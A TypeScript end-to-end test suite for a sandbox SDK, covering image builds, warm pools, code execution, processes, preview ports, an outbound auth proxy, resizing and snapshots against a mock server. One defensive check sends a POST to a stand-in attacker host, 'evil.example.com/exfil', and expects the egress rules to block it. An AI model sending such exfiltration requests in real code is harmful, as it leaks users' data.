import { createServer, type IncomingMessage, type ServerResponse } from "node:http";
import type { AddressInfo } from "node:net";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import {
  FRONTIER_SANDBOX_TEMPLATES,
  SandboxImage,
  SandboxImageBuilder,
  SandboxImageManager,
  createDockerBackend,
  createOmegaHostedBackend,
  createSandbox,
  toLangChainSandboxBackend
} from "./index.js";

function readBody(req: IncomingMessage): Promise<string> {
  return new Promise((resolve, reject) => {
    const chunks: Buffer[] = [];
    req.on("data", (chunk: Buffer) => chunks.push(chunk));
    req.on("end", () => resolve(Buffer.concat(chunks).toString("utf8")));
    req.on("error", reject);
  });
}

describe("Best-of-the-world Sandbox SDK + LangChain SandboxBackendProtocol E2E", () => {
  const files = new Map<string, Map<string, Uint8Array>>();
  const images = new Map<string, Record<string, unknown>>();
  const processes = new Map<string, Record<string, unknown>>();
  const authProxyRules = new Map<string, unknown[]>();
  const snapshots = new Map<string, { id: string; name?: string; files: Map<string, Uint8Array> }>();
  const states = new Map<string, string>();
  const lastCreatePayloads: Record<string, unknown>[] = [];
  let seq = 0;
  let serverUrl = "";
  let closeServer: () => Promise<void>;

  beforeAll(async () => {
    for (const tpl of FRONTIER_SANDBOX_TEMPLATES) {
      images.set(tpl.id, {
        id: tpl.id,
        name: tpl.id,
        tag: "latest",
        baseImage: tpl.baseImage,
        contentDigest: tpl.contentDigest,
        dockerfile: tpl.dockerfile,
        status: "ready",
        source: "frontier",
        exposedPorts: tpl.exposedPorts,
        gpuRequired: tpl.gpuRequired,
        warmPoolTarget: 4,
        warmPoolReady: 4
      });
    }

    const server = createServer(async (req: IncomingMessage, res: ServerResponse) => {
      const url = new URL(req.url ?? "/", "http://127.0.0.1");
      const method = req.method ?? "GET";
      const path = url.pathname;
      const sendJson = (status: number, body: unknown): void => {
        res.writeHead(status, { "Content-Type": "application/json" });
        res.end(JSON.stringify(body));
      };

      if (method === "GET" && path === "/workspace/sandboxes/images") {
        sendJson(200, { images: [...images.values()] });
        return;
      }
      if (method === "POST" && path === "/workspace/sandboxes/images/build") {
        const body = JSON.parse(await readBody(req)) as Record<string, unknown>;
        const id = `img_${++seq}`;
        const record = {
          id,
          name: body["name"],
          tag: body["tag"] ?? "latest",
          baseImage: body["baseImage"] ?? "python:3.12-slim-bookworm",
          contentDigest: `sha256:${"a".repeat(63)}${seq % 10}`,
          dockerfile: body["dockerfile"],
          status: "ready",
          source: "custom",
          exposedPorts: body["exposedPorts"] ?? [],
          gpuRequired: body["gpuRequired"] === true,
          warmPoolTarget: body["warmPoolTarget"] ?? 0,
          warmPoolReady: body["warmPoolTarget"] ?? 0,
          buildLogs: ["Step 1/3 : FROM base", "Step 2/3 : RUN install [CACHED]", "Step 3/3 : Successfully built"]
        };
        images.set(id, record);
        if ((req.headers.accept ?? "").includes("text/event-stream")) {
          res.writeHead(200, { "Content-Type": "text/event-stream" });
          for (const line of record.buildLogs) {
            res.write(`event: log\ndata: ${JSON.stringify({ line })}\n\n`);
          }
          res.write(`event: done\ndata: ${JSON.stringify({ image: record })}\n\n`);
          res.end();
          return;
        }
        sendJson(201, { image: record });
        return;
      }
      const imgTag = /^\/workspace\/sandboxes\/images\/([^/]+)\/tag$/.exec(path);
      if (method === "POST" && imgTag) {
        const id = decodeURIComponent(imgTag[1]!);
        const body = JSON.parse(await readBody(req)) as { tag: string };
        const rec = images.get(id);
        if (!rec) { sendJson(404, { error: "not_found" }); return; }
        rec["tag"] = body.tag;
        sendJson(200, { image: rec });
        return;
      }
      const imgWarm = /^\/workspace\/sandboxes\/images\/([^/]+)\/warm$/.exec(path);
      if (method === "POST" && imgWarm) {
        const id = decodeURIComponent(imgWarm[1]!);
        const body = JSON.parse(await readBody(req)) as { target: number };
        const rec = images.get(id);
        if (!rec) { sendJson(404, { error: "not_found" }); return; }
        rec["warmPoolTarget"] = body.target;
        rec["warmPoolReady"] = body.target;
        sendJson(200, {
          bucket: {
            imageOrTemplate: id,
            target: body.target,
            ready: body.target,
            claims: 12,
            misses: 0,
            p50ClaimMs: 81.49,
            p95ClaimMs: 118.2
          }
        });
        return;
      }
      const imgOne = /^\/workspace\/sandboxes\/images\/([^/]+)$/.exec(path);
      if (imgOne) {
        const id = decodeURIComponent(imgOne[1]!);
        if (method === "GET") {
          const rec = images.get(id);
          if (!rec) { sendJson(404, { error: "not_found" }); return; }
          sendJson(200, { image: rec });
          return;
        }
        if (method === "DELETE") {
          images.delete(id);
          sendJson(200, { deleted: true });
          return;
        }
      }
      if (method === "GET" && path === "/workspace/sandboxes/warm-pool") {
        sendJson(200, {
          warmPool: {
            totalReady: 16,
            totalTarget: 16,
            hitRate: 0.985,
            p50ClaimMs: 81.49,
            p95ClaimMs: 124.5,
            buckets: [
              { imageOrTemplate: "python-ml", target: 6, ready: 6, claims: 90, misses: 1, p50ClaimMs: 79.2, p95ClaimMs: 118.0 },
              { imageOrTemplate: "node-fullstack", target: 6, ready: 6, claims: 64, misses: 1, p50ClaimMs: 82.1, p95ClaimMs: 125.4 }
            ]
          }
        });
        return;
      }

      if (method === "POST" && path === "/workspace/sandboxes") {
        const body = JSON.parse(await readBody(req)) as Record<string, unknown>;
        lastCreatePayloads.push(body);
        const id = `sbx_${String(++seq).padStart(24, "0")}`;
        states.set(id, "active");
        files.set(id, new Map());
        if (Array.isArray(body["authProxy"])) authProxyRules.set(id, body["authProxy"] as unknown[]);
        sendJson(201, { sandbox: { id, state: "active", name: body["name"] ?? id, template: body["template"] ?? "python-ml" } });
        return;
      }

      const fileDownloadUrl = /^\/workspace\/sandboxes\/([^/]+)\/files\/download-url$/.exec(path);
      if (method === "POST" && fileDownloadUrl) {
        const id = decodeURIComponent(fileDownloadUrl[1]!);
        const body = JSON.parse(await readBody(req)) as { path: string; ttlSeconds?: number };
        sendJson(200, {
          url: `${serverUrl}/signed-downloads/${id}/${encodeURIComponent(body.path)}?token=sig_ok`,
          expiresAt: new Date(Date.now() + (body.ttlSeconds ?? 300) * 1000).toISOString()
        });
        return;
      }

      const fileMatch = /^\/workspace\/sandboxes\/([^/]+)\/files\/(.+)$/.exec(path);
      if (fileMatch) {
        const id = decodeURIComponent(fileMatch[1]!);
        const rel = fileMatch[2]!.split("/").map(decodeURIComponent).join("/");
        const store = files.get(id);
        if (!store) { sendJson(404, { error: "not_found" }); return; }
        if (method === "PUT") {
          const body = JSON.parse(await readBody(req)) as { content: string; encoding?: string };
          const bytes = body.encoding === "base64" ? Uint8Array.from(Buffer.from(body.content, "base64")) : new TextEncoder().encode(body.content);
          store.set(rel, bytes);
          sendJson(200, { ok: true });
          return;
        }
        if (method === "GET") {
          const bytes = store.get(rel);
          if (!bytes) { sendJson(404, { error: "not_found" }); return; }
          sendJson(200, { file: { path: rel, contentBase64: Buffer.from(bytes).toString("base64") } });
          return;
        }
      }

      const codeMatch = /^\/workspace\/sandboxes\/([^/]+)\/code$/.exec(path);
      if (method === "POST" && codeMatch) {
        const body = JSON.parse(await readBody(req)) as { code: string; contextId?: string };
        const ctx = body.contextId ?? `ctx_${++seq}`;
        res.writeHead(200, { "Content-Type": "text/event-stream" });
        res.write(`event: started\ndata: ${JSON.stringify({ contextId: ctx, executionCount: 1 })}\n\n`);
        res.write(`event: stdout\ndata: ${JSON.stringify({ data: `ran:${body.code}\n` })}\n\n`);
        res.write(`event: artifact\ndata: ${JSON.stringify({ mimeType: "image/png", encoding: "base64", title: "loss_curve.png", data: "iVBORw0KGgo=" })}\n\n`);
        res.write(`event: result\ndata: ${JSON.stringify({ value: 42 })}\n\n`);
        res.write(`event: end\ndata: ${JSON.stringify({ ok: true })}\n\n`);
        res.end();
        return;
      }

      const procSignal = /^\/workspace\/sandboxes\/([^/]+)\/processes\/([^/]+)\/signal$/.exec(path);
      if (method === "POST" && procSignal) {
        const pid = decodeURIComponent(procSignal[2]!);
        const body = JSON.parse(await readBody(req)) as { signal?: string };
        if (!["TERM", "KILL", "INT", "HUP"].includes(body.signal ?? "")) {
          sendJson(400, { code: "validation", message: "invalid signal" });
          return;
        }
        const proc = processes.get(pid);
        if (proc) proc["status"] = "stopped";
        sendJson(202, { execId: pid, signal: body.signal, delivered: true });
        return;
      }
      const procStdin = /^\/workspace\/sandboxes\/([^/]+)\/processes\/([^/]+)\/stdin$/.exec(path);
      if (method === "POST" && procStdin) {
        const pid = decodeURIComponent(procStdin[2]!);
        const body = JSON.parse(await readBody(req)) as { data: string; close?: boolean };
        const proc = processes.get(pid);
        if (proc) proc["logs"] = `${String(proc["logs"] ?? "")}stdin:${body.data}`;
        sendJson(202, { execId: pid, bytes: body.data.length, closed: body.close === true });
        return;
      }
      const procLogs = /^\/workspace\/sandboxes\/([^/]+)\/processes\/([^/]+)\/logs$/.exec(path);
      if (method === "GET" && procLogs) {
        const pid = decodeURIComponent(procLogs[2]!);
        const proc = processes.get(pid);
        sendJson(200, { logs: proc?.["logs"] ?? "" });
        return;
      }
      const procList = /^\/workspace\/sandboxes\/([^/]+)\/processes$/.exec(path);
      if (method === "GET" && procList) {
        const id = decodeURIComponent(procList[1]!);
        sendJson(200, { processes: [...processes.values()].filter((p) => p["sandboxId"] === id) });
        return;
      }
      const execMatch = /^\/workspace\/sandboxes\/([^/]+)\/exec$/.exec(path);
      if (execMatch) {
        const id = decodeURIComponent(execMatch[1]!);
        if (method === "POST") {
          const body = JSON.parse(await readBody(req)) as { command: string; detached?: boolean; stdinOpen?: boolean };
          if (body.detached === true) {
            const pid = `proc_${++seq}`;
            const proc = { id: pid, sandboxId: id, command: body.command, status: "running", stdinOpen: body.stdinOpen === true, logs: `started:${body.command}\n` };
            processes.set(pid, proc);
            sendJson(201, { execId: pid, process: proc });
            return;
          }
          const store = files.get(id) ?? new Map<string, Uint8Array>();
          if (body.command.includes("os.listdir")) {
            const entries = [...store.keys()].map((k) => ({ path: `/workspace/${k}`, isDir: false, sizeBytes: store.get(k)!.byteLength }));
            sendJson(200, { exec: { exitCode: 0, stdout: JSON.stringify(entries), stderr: "" } });
            return;
          }
          if (body.command.includes("root.glob")) {
            const entries = [...store.keys()]
              .filter((k) => k.endsWith(".py"))
              .map((k) => ({ path: `/workspace/${k}`, isDir: false, sizeBytes: store.get(k)!.byteLength }));
            sendJson(200, { exec: { exitCode: 0, stdout: JSON.stringify(entries), stderr: "" } });
            return;
          }
          if (body.command.includes("os.walk")) {
            const matches: { path: string; line: number; text: string }[] = [];
            for (const [k, bytes] of store.entries()) {
              const lines = new TextDecoder().decode(bytes).split("\n");
              lines.forEach((line, idx) => {
                if (line.includes("OMEGA_MARKER")) matches.push({ path: `/workspace/${k}`, line: idx + 1, text: line });
              });
            }
            sendJson(200, { exec: { exitCode: 0, stdout: JSON.stringify(matches), stderr: "" } });
            return;
          }
          sendJson(200, { exec: { exitCode: 0, stdout: `exec_ok:${body.command}\n`, stderr: "" } });
          return;
        }
      }

      const svcPreview = /^\/workspace\/sandboxes\/([^/]+)\/services\/([^/]+)\/preview-token$/.exec(path);
      if (method === "POST" && svcPreview) {
        const id = decodeURIComponent(svcPreview[1]!);
        const target = decodeURIComponent(svcPreview[2]!);
        sendJson(200, {
          url: `https://${target}-${id.slice(0, 10)}.preview.omega.test`,
          expiresAt: new Date(Date.now() + 900_000).toISOString()
        });
        return;
      }
      const svcList = /^\/workspace\/sandboxes\/([^/]+)\/services$/.exec(path);
      if (svcList) {
        const id = decodeURIComponent(svcList[1]!);
        if (method === "POST") {
          const body = JSON.parse(await readBody(req)) as { id: string; command: string; ports: Array<{ containerPort: number; protocol?: string }> };
          const port = body.ports?.[0]?.containerPort ?? 0;
          const protocol = body.ports?.[0]?.protocol ?? "http";
          sendJson(201, {
            service: {
              id: body.id,
              ports: [{ containerPort: port, protocol }],
              status: "running",
              previewUrl: `https://${port}-${id.slice(0, 10)}.preview.omega.test`
            }
          });
          return;
        }
        sendJson(200, { services: [{ id: "web-5173", ports: [{ containerPort: 5173, protocol: "http" }], status: "running", hmr: true }] });
        return;
      }

      const apForward = /^\/workspace\/sandboxes\/([^/]+)\/auth-proxy\/forward$/.exec(path);
      if (method === "POST" && apForward) {
        const id = decodeURIComponent(apForward[1]!);
        const body = JSON.parse(await readBody(req)) as { url: string; method?: string };
        const host = new URL(body.url).hostname;
        const rules = (authProxyRules.get(id) ?? []) as { id?: string; hostPattern: string; secretRef: string }[];
        const matched = rules.find((r) => host === r.hostPattern || host.endsWith(r.hostPattern.replace(/^\*/u, "")));
        if (!matched) { sendJson(403, { error: "egress_host_blocked" }); return; }
        sendJson(200, {
          response: {
            status: 200,
            host,
            injectedRuleId: matched.id ?? matched.secretRef,
            headers: { "x-injected-by": "omega-auth-proxy" },
            body: JSON.stringify({ ok: true, secretRef: matched.secretRef })
          }
        });
        return;
      }
      const apRules = /^\/workspace\/sandboxes\/([^/]+)\/auth-proxy$/.exec(path);
      if (apRules) {
        const id = decodeURIComponent(apRules[1]!);
        if (method === "GET") { sendJson(200, { rules: authProxyRules.get(id) ?? [] }); return; }
        if (method === "PUT") {
          const body = JSON.parse(await readBody(req)) as { rules: unknown[] };
          authProxyRules.set(id, body.rules);
          sendJson(200, { rules: body.rules });
          return;
        }
      }

      const resizeMatch = /^\/workspace\/sandboxes\/([^/]+)\/resize$/.exec(path);
      if (method === "POST" && resizeMatch) {
        const id = decodeURIComponent(resizeMatch[1]!);
        const body = JSON.parse(await readBody(req)) as { cpu?: number; memoryMb?: number; gpu?: string | null };
        if (!states.has(id)) { sendJson(404, { error: "not_found" }); return; }
        const prev = { cpu: 2, memoryMb: 4096, gpu: null as string | null };
        const next = {
          cpu: body.cpu ?? prev.cpu,
          memoryMb: body.memoryMb ?? prev.memoryMb,
          gpu: body.gpu !== undefined ? body.gpu : prev.gpu
        };
        const direction = next.cpu > prev.cpu || next.memoryMb > prev.memoryMb || (next.gpu && !prev.gpu) ? "upscale" : "downscale";
        sendJson(200, {
          resize: {
            sandboxId: id,
            previous: prev,
            current: next,
            direction,
            transitionEpochSec: Math.floor(Date.now() / 1000),
            resizeDurationMs: 14.2,
            statePreserved: true,
            hourlyRateUsd: Number((next.cpu * 0.048 + (next.memoryMb / 1024) * 0.015).toFixed(4))
          }
        });
        return;
      }

      if (method === "PUT" && path === "/workspace/sandboxes/warm-pool/policy") {
        const body = JSON.parse(await readBody(req)) as Record<string, unknown>;
        sendJson(200, { policy: body });
        return;
      }

      const snapCreate = /^\/workspace\/sandboxes\/([^/]+)\/snapshots$/.exec(path);
      if (snapCreate) {
        const id = decodeURIComponent(snapCreate[1]!);
        if (method === "POST") {
          const body = JSON.parse(await readBody(req)) as { name?: string };
          const snapId = `snap_${++seq}`;
          snapshots.set(snapId, { id: snapId, ...(body.name !== undefined ? { name: body.name } : {}), files: new Map(files.get(id) ?? []) });
          sendJson(201, { snapshot: { id: snapId, name: body.name } });
          return;
        }
        sendJson(200, { snapshots: [...snapshots.values()].map((s) => ({ id: s.id, name: s.name })) });
        return;
      }
      const snapRestore = /^\/workspace\/sandboxes\/([^/]+)\/snapshots\/([^/]+)\/restore$/.exec(path);
      if (method === "POST" && snapRestore) {
        const snapId = decodeURIComponent(snapRestore[2]!);
        const snap = snapshots.get(snapId);
        const newId = `sbx_${String(++seq).padStart(24, "0")}`;
        states.set(newId, "active");
        files.set(newId, new Map(snap?.files ?? []));
        sendJson(201, { sandbox: { id: newId, state: "active" } });
        return;
      }

      const lifecycle = /^\/workspace\/sandboxes\/([^/]+)\/(pause|hibernate|resume|fork)$/.exec(path);
      if (method === "POST" && lifecycle) {
        const id = decodeURIComponent(lifecycle[1]!);
        const verb = lifecycle[2]!;
        if (verb === "fork") {
          const newId = `sbx_${String(++seq).padStart(24, "0")}`;
          states.set(newId, "active");
          files.set(newId, new Map(files.get(id) ?? []));
          sendJson(201, { sandbox: { id: newId, state: "active" } });
          return;
        }
        states.set(id, verb === "resume" ? "active" : verb === "pause" ? "paused" : "hibernated");
        sendJson(200, { sandbox: { id, state: states.get(id) } });
        return;
      }

      const deleteMatch = /^\/workspace\/sandboxes\/([^/]+)$/.exec(path);
      if (method === "DELETE" && deleteMatch) {
        states.set(decodeURIComponent(deleteMatch[1]!), "destroyed");
        sendJson(200, { deleted: true });
        return;
      }

      sendJson(404, { error: "not_found", path });
    });

    await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
    const addr = server.address() as AddressInfo;
    serverUrl = `http://127.0.0.1:${addr.port}`;
    closeServer = () => new Promise<void>((resolve, reject) => server.close((e) => (e ? reject(e) : resolve())));
  });

  afterAll(async () => {
    await closeServer();
  });

  it("builds deterministic frontier templates, fluent Modal-style images, and custom Dockerfiles with streaming logs", async () => {
    expect(FRONTIER_SANDBOX_TEMPLATES.map((t) => t.id)).toEqual([
      "python-ml",
      "node-fullstack",
      "rust-systems",
      "go-cloud",
      "browser-playwright",
      "gpu-cuda"
    ]);
    const fluent = SandboxImage.fromBase("python:3.12-slim-bookworm")
      .aptInstall("git", "curl")
      .uvInstall("fastapi", "uvicorn")
      .workdir("/workspace")
      .env({ APP_ENV: "production" })
      .expose(8000)
      .build();
    expect(fluent.contentDigest).toMatch(/^sha256:[a-f0-9]{64}$/);
    expect(fluent.dockerfile).toContain("uv pip install --system --no-cache 'fastapi' 'uvicorn'");
    expect(fluent.exposedPorts).toEqual([8000]);

    const fromDf = SandboxImageBuilder.fromDockerfile("FROM golang:1.24-bookworm\nWORKDIR /app\nEXPOSE 8080 9090\n").build();
    expect(fromDf.baseImage).toBe("golang:1.24-bookworm");
    expect(fromDf.exposedPorts).toEqual([8080, 9090]);

    const gpuPreset = SandboxImage.gpuCuda().build();
    expect(gpuPreset.gpuRequired).toBe(true);
    expect(gpuPreset.templateId).toBe("gpu-cuda");

    const backend = createOmegaHostedBackend({ apiKey: "test-key", apiUrl: serverUrl });
    const manager = new SandboxImageManager(backend);
    const logs: string[] = [];
    const built = await manager.build(fluent, {
      name: "agent-fastapi",
      tag: "v1",
      warmPoolTarget: 4,
      onLog: (line) => logs.push(line)
    });
    expect(built.status).toBe("ready");
    expect(logs.length).toBe(3);

    const tagged = await manager.tag(built.id, "prod");
    expect(tagged.tag).toBe("prod");

    const warmBucket = await manager.warm(built.id, 8);
    expect(warmBucket.ready).toBe(8);
    expect(warmBucket.p50ClaimMs).toBeLessThan(100);

    const pool = await manager.warmPoolStatus();
    expect(pool.totalReady).toBe(16);
    expect(pool.hitRate).toBeGreaterThan(0.95);
    expect(pool.p50ClaimMs).toBe(81.49);

    const allImages = await manager.list();
    expect(allImages.length).toBeGreaterThanOrEqual(7);
    await manager.delete(built.id);
  });

  it("exercises full Sandbox lifecycle, stateful Code Interpreter w/ artifacts, background daemons, live preview ports, Auth Proxy, and LangChain SandboxBackendProtocol", async () => {
    const sandbox = await createSandbox({
      provider: "omega",
      apiKey: "test-key",
      apiUrl: serverUrl,
      name: "agent-workbench",
      template: "python-ml",
      cpu: 4,
      memoryMb: 8192,
      gpu: "L4",
      warmPool: true,
      threadId: "thr_99",
      agentId: "agt_coder",
      hardTtlSeconds: 7200,
      network: "open",
      authProxy: [{ id: "gh-rule", hostPattern: "api.github.com", authScheme: "bearer", secretRef: "GITHUB_TOKEN" }],
      volumes: [{ volumeId: "vol_shared_1", mountPath: "/mnt/shared" }]
    });

    try {
      expect(lastCreatePayloads[0]?.["limits"]).toEqual({ cpus: 4, memoryMb: 8192 });
      expect(lastCreatePayloads[0]?.["network"]).toBe("full");
      expect(lastCreatePayloads[0]?.["metadata"]).toEqual({ threadId: "thr_99", agentId: "agt_coder" });
      expect(lastCreatePayloads[0]?.["volumes"]).toEqual([{ id: "vol_shared_1", mountPoint: "/mnt/shared" }]);
      expect(lastCreatePayloads[0]?.["gpu"]).toBeUndefined();
      expect(lastCreatePayloads[0]?.["allowHosts"]).toBeUndefined();

      // 1. Stateful Code Interpreter with rich PNG chart artifact
      const cell = await sandbox.code.run("plot(x, y)", { language: "python" });
      expect(cell.ok).toBe(true);
      expect(cell.contextId).toBeTruthy();
      expect(cell.artifacts?.[0]?.mimeType).toBe("image/png");
      expect(cell.artifacts?.[0]?.title).toBe("loss_curve.png");

      // 2. Background daemons / processes
      const proc = await sandbox.processes.start("vite --port 5173", { stdinOpen: true });
      expect(proc.status).toBe("running");
      await sandbox.processes.writeStdin(proc.id, "reload\n");
      const procLogs = await sandbox.processes.logs(proc.id);
      expect(procLogs).toContain("stdin:reload");
      expect((await sandbox.processes.list()).some((p) => p.id === proc.id)).toBe(true);
      await sandbox.processes.stop(proc.id);

      // 3. Bolt-grade live HTTPS port preview w/ HMR
      const preview = await sandbox.ports.expose(5173, { name: "web-5173", hmr: true });
      expect(preview.url).toMatch(/^https:\/\/5173-/);
      const ports = await sandbox.ports.list();
      expect(ports[0]?.hmr).toBe(true);

      // 4. Outbound Auth Proxy (credential injected at proxy, never in sandbox env)
      const rules = await sandbox.authProxy.getRules();
      expect(rules).toHaveLength(1);
      const proxied = await sandbox.authProxy.request({ url: "https://api.github.com/user", method: "GET" });
      expect(proxied.status).toBe(200);
      expect(proxied.injectedRuleId).toBe("gh-rule");
      await expect(
        sandbox.authProxy.request({ url: "https://evil.example.com/exfil", method: "POST" })
      ).rejects.toThrow();

      // 5. Filesystem + LangChain DeepAgents SandboxBackendProtocol parity
      const lc = toLangChainSandboxBackend(sandbox);
      expect(lc.id).toBe(sandbox.id);
      await lc.uploadFiles([["/workspace/main.py", "def run():\n    return 'OMEGA_MARKER_v1'\n"]]);
      const editRes = await lc.edit("/workspace/main.py", "OMEGA_MARKER_v1", "OMEGA_MARKER_v2");
      expect(editRes.occurrences).toBe(1);
      const numbered = await lc.read("/workspace/main.py", 0, 10);
      expect(numbered).toContain("OMEGA_MARKER_v2");
      const globbed = await lc.globInfo("**/*.py", "/workspace");
      expect(globbed.some((f) => f.path.endsWith("main.py"))).toBe(true);
      const grepped = await lc.grepRaw("OMEGA_MARKER", "/workspace", "*.py");
      expect(grepped).toHaveLength(1);
      expect(grepped[0]?.line).toBe(2);
      const dl = await lc.downloadFiles(["/workspace/main.py"]);
      expect(new TextDecoder().decode(dl[0]!.content!)).toContain("OMEGA_MARKER_v2");
      const signed = await sandbox.files.generateDownloadUrl("/workspace/main.py", { ttlSeconds: 600 });
      expect(signed.url).toContain("token=sig_ok");

      // 6. Vertical live resize (upscale + GPU promote + downscale + GPU detach) preserving filesystem state
      const up = await sandbox.resize({ cpu: 8, memoryMb: 16384, gpu: "H100" });
      expect(up.direction).toBe("upscale");
      expect(up.current.cpu).toBe(8);
      expect(up.current.gpu).toBe("H100");
      expect(up.statePreserved).toBe(true);
      const down = await sandbox.resize({ cpu: 1, memoryMb: 1024, gpu: null });
      expect(down.direction).toBe("downscale");
      expect(down.current.cpu).toBe(1);
      expect(down.current.gpu).toBeNull();
      expect(await sandbox.files.readText("/workspace/main.py")).toContain("OMEGA_MARKER_v2");

      // 7. Horizontal warm-pool autoscaler policy
      const autoscaler = await new SandboxImageManager(
        createOmegaHostedBackend({ apiUrl: serverUrl, apiKey: "test-key" })
      ).configureAutoscaler({
        imageOrTemplate: "python-ml",
        minWarm: 4,
        maxActive: 500,
        targetHeadroom: 0.25,
        idlePauseSec: 300,
        scaleDownCooldownSec: 60
      });
      expect(autoscaler.maxActive).toBe(500);

      // 8. Pause, resume, snapshot, fork
      await sandbox.pause();
      await sandbox.resume();
      const snap = await sandbox.snapshot({ name: "checkpoint-1" });
      const forks = await sandbox.fork({ count: 2 });
      expect(forks).toHaveLength(2);
      const restored = await sandbox.restoreSnapshot(snap.id);
      expect(await restored.files.readText("/workspace/main.py")).toContain("OMEGA_MARKER_v2");
      await restored.close();
      for (const f of forks) await f.close();
    } finally {
      await sandbox.close();
    }
  });

  it("supports pluggable local Docker OCI backend via the exact same ManagedHostedSandbox interface", async () => {
    const calls: string[][] = [];
    const docker = createDockerBackend({
      image: "python:3.12-slim-bookworm",
      network: "none",
      cpus: 2,
      memoryMb: 2048,
      execDocker: async (args) => {
        calls.push([...args]);
        if (args[0] === "run") return { stdout: "container_id\n", stderr: "", exitCode: 0 };
        if (args[0] === "inspect") return { stdout: "running\n", stderr: "", exitCode: 0 };
        if (args[0] === "exec" && args.join(" ").includes("base64 -w")) {
          return { stdout: Buffer.from("hello-docker").toString("base64"), stderr: "", exitCode: 0 };
        }
        return { stdout: "ok\n", stderr: "", exitCode: 0 };
      }
    });
    expect(docker.service).toBe("docker");
    expect(docker.networkBlocked).toBe(true);
    const id = await docker.create();
    expect(id).toMatch(/^omega-sbx-docker-/);
    expect(calls[0]).toContain("--cap-drop");
    expect(calls[0]).toContain("ALL");
    expect(calls[0]).toContain("none");
    await docker.writeFile(id, "/workspace/a.txt", new TextEncoder().encode("hello-docker"));
    expect(new TextDecoder().decode(await docker.readFile(id, "/workspace/a.txt"))).toBe("hello-docker");
    expect((await docker.getInfo!(id)).state).toBe("running");
    await docker.remove(id);
  });
});
